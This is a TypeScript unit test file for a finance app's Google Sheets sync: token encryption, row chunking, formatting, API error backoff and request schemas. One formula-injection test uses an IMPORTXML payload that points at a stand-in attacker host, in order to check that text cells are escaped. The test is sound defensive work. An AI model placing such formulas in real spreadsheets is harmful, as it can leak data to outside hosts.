import { describe, expect, it } from 'bun:test';
import crypto from 'node:crypto';
import { GOOGLE_SHEETS_SCOPES, GOOGLE_SHEETS_SYNC_MODULES } from '@/constants/google-sheets';
import { decryptSecret, encryptSecret, resolveAes256Key } from '@/lib/crypto';
import {
  registerWorkspaceConnectionSchema,
  syncGoogleSheetsSchema,
  updateGoogleSettingsSchema,
} from '../schema';
import {
  buildDataTabFormattingRequests,
  buildSummaryFormattingRequests,
  buildSummaryTabRows,
  chunkRows,
  columnNumberToA1,
  formatSheetTitleForRange,
  getCurrencySheetPattern,
  isGoogleTokenRevokedError,
  isRetryableGoogleError,
  isSpreadsheetNotFoundError,
  sanitizeDataTabCell,
  withExponentialBackoff,
} from '../sheets-engine';

describe('AES-256-GCM token encryption (src/lib/crypto.ts)', () => {
  const hexKey = crypto.randomBytes(32).toString('hex');
  const base64Key = crypto.randomBytes(32).toString('base64');

  it('encrypts and decrypts refresh tokens with unique IVs per call', () => {
    const token = '1//0gFakeRefreshTokenExampleForUnitTesting';
    const first = encryptSecret(token, hexKey);
    const second = encryptSecret(token, hexKey);

    expect(first).not.toBe(second);
    expect(first.startsWith('v1:')).toBe(true);
    expect(decryptSecret(first, hexKey)).toBe(token);
    expect(decryptSecret(second, hexKey)).toBe(token);
  });

  it('supports 32-byte base64 keys and rejects short keys', () => {
    const keyBuf = resolveAes256Key(base64Key);
    expect(keyBuf.length).toBe(32);

    const encrypted = encryptSecret('refresh-token-base64-test', base64Key);
    expect(decryptSecret(encrypted, base64Key)).toBe('refresh-token-base64-test');

    expect(() => resolveAes256Key('too-short')).toThrow();
  });

  it('rejects tampered ciphertext, auth tags, or wrong encryption keys', () => {
    const encrypted = encryptSecret('sensitive-refresh-token', hexKey);
    const [version, iv, tag, cipher] = encrypted.split(':');
    const tamperedCipher = `${cipher.slice(0, -2)}${cipher.endsWith('aa') ? 'bb' : 'aa'}`;
    const tamperedPayload = [version, iv, tag, tamperedCipher].join(':');

    expect(() => decryptSecret(tamperedPayload, hexKey)).toThrow();
    expect(() => decryptSecret(encrypted, base64Key)).toThrow();
    expect(() => decryptSecret('v0:invalid', hexKey)).toThrow();
  });
});

describe('Google Sheets chunking, formatting, and Summary engine', () => {
  it('chunks large row matrices into exact 5,000-row batches', () => {
    const rows = Array.from({ length: 12_345 }, (_, i) => [i + 1]);
    const chunks = chunkRows(rows, 5_000);

    expect(chunks.length).toBe(3);
    expect(chunks[0].length).toBe(5_000);
    expect(chunks[1].length).toBe(5_000);
    expect(chunks[2].length).toBe(2_345);
  });

  it('converts column numbers to A1 letters and quotes sheet names with spaces', () => {
    expect(columnNumberToA1(1)).toBe('A');
    expect(columnNumberToA1(12)).toBe('L');
    expect(columnNumberToA1(27)).toBe('AA');
    expect(formatSheetTitleForRange('Income')).toBe('Income');
    expect(formatSheetTitleForRange('Group Expenses')).toBe("'Group Expenses'");
  });

  it('neutralizes formula injection on text cells while keeping numeric values raw', () => {
    expect(sanitizeDataTabCell('=IMPORTXML("https://evil.example","//a")', 'text')).toBe(
      '\'=IMPORTXML("https://evil.example","//a")',
    );
    expect(sanitizeDataTabCell('+SUM(A1:A5)', 'text')).toBe("'+SUM(A1:A5)");
    expect(sanitizeDataTabCell(1245.5, 'money')).toBe(1245.5);
    expect(sanitizeDataTabCell('450.25', 'money')).toBe(450.25);
    expect(sanitizeDataTabCell('', 'money')).toBe('');
  });

  it('builds Summary tab formulas and native Column Chart formatting requests', () => {
    const rows = buildSummaryTabRows({
      currencyCode: 'INR',
      syncedAtIso: '2026-12-13T10:00:00.000Z',
      syncedModules: GOOGLE_SHEETS_SYNC_MODULES,
    });

    expect(rows[0][0]).toBe('FinFlow Financial Summary');
    expect(rows[4][1]).toBe('=SUM(Income!C2:C)');
    expect(rows[5][1]).toBe('=SUM(Expenses!C2:C)');
    expect(rows[6][1]).toBe('=B5-B6');
    expect(rows[7][1]).toBe('=IF(B5>0,(B5-B6)/B5,0)');
    expect(rows[12][1]).toBe("=SUM('Group Expenses'!D2:D)");

    const pattern = getCurrencySheetPattern('INR');
    expect(pattern).toBe('"₹"#,##0.00');

    const summaryReqs = buildSummaryFormattingRequests(0, [101, 102], pattern);
    const deleteChartReqs = summaryReqs.filter((r) => Boolean(r.deleteEmbeddedObject));
    const addChartReqs = summaryReqs.filter((r) => Boolean(r.addChart));
    expect(deleteChartReqs.length).toBe(2);
    expect(addChartReqs.length).toBe(1);

    const dataReqs = buildDataTabFormattingRequests(
      1,
      [
        { header: 'Date', kind: 'date' },
        { header: 'Merchant', kind: 'text' },
        { header: 'Amount', kind: 'money' },
        { header: 'Rate', kind: 'number' },
      ],
      25,
      pattern,
    );
    expect(dataReqs.some((r) => r.updateSheetProperties?.properties?.gridProperties?.frozenRowCount === 1)).toBe(true);
    expect(dataReqs.some((r) => Boolean(r.autoResizeDimensions))).toBe(true);
  });
});

describe('Google API error classification & exponential backoff', () => {
  it('classifies revoked tokens, quota errors, and missing spreadsheets accurately', () => {
    const revokedErr = { response: { status: 400, data: { error: 'invalid_grant' } } };
    const unauthorizedErr = { response: { status: 401 } };
    const quotaErr = {
      response: {
        status: 403,
        data: { error: { errors: [{ reason: 'userRateLimitExceeded' }] } },
      },
    };
    const rate429 = { response: { status: 429 } };
    const notFound = { response: { status: 404 } };

    expect(isGoogleTokenRevokedError(revokedErr)).toBe(true);
    expect(isGoogleTokenRevokedError(unauthorizedErr)).toBe(true);
    expect(isRetryableGoogleError(revokedErr)).toBe(false);
    expect(isRetryableGoogleError(quotaErr)).toBe(true);
    expect(isRetryableGoogleError(rate429)).toBe(true);
    expect(isSpreadsheetNotFoundError(notFound)).toBe(true);
  });

  it('retries quota errors with exponential backoff and aborts immediately on revoked tokens', async () => {
    let attempts = 0;
    const delays: number[] = [];
    const result = await withExponentialBackoff(
      async () => {
        attempts += 1;
        if (attempts < 3) {
          throw { response: { status: 429, data: { error: { message: 'Quota exceeded' } } } };
        }
        return 'ok';
      },
      {
        maxAttempts: 4,
        baseDelayMs: 100,
        maxDelayMs: 1_000,
        sleepFn: async (ms) => {
          delays.push(ms);
        },
      },
    );

    expect(result).toBe('ok');
    expect(attempts).toBe(3);
    expect(delays.length).toBe(2);
    expect(delays[0]).toBeGreaterThanOrEqual(100);
    expect(delays[1]).toBeGreaterThanOrEqual(200);

    let revokedAttempts = 0;
    let caughtRevoked: unknown = null;
    try {
      await withExponentialBackoff(
        async () => {
          revokedAttempts += 1;
          throw { response: { status: 401, data: { error: 'invalid_grant' } } };
        },
        { maxAttempts: 4, sleepFn: async () => undefined },
      );
    } catch (err) {
      caughtRevoked = err;
    }
    expect(caughtRevoked).toBeDefined();
    expect(revokedAttempts).toBe(1);
  });

  it('enforces least-privilege scopes and validates Zod request schemas', () => {
    expect([...GOOGLE_SHEETS_SCOPES]).toEqual([
      'https://www.googleapis.com/auth/spreadsheets',
      'https://www.googleapis.com/auth/drive.file',
    ]);

    expect(syncGoogleSheetsSchema.safeParse({ modules: ['income', 'expenses'] }).success).toBe(true);
    expect(syncGoogleSheetsSchema.safeParse({ modules: [] }).success).toBe(false);
    expect(updateGoogleSettingsSchema.safeParse({}).success).toBe(false);
    expect(updateGoogleSettingsSchema.safeParse({ autoDailySync: true }).success).toBe(true);
    expect(
      registerWorkspaceConnectionSchema.safeParse({ email: 'user@example.com' }).success,
    ).toBe(true);
    expect(registerWorkspaceConnectionSchema.safeParse({ email: 'not-an-email' }).success).toBe(
      false,
    );
  });
});
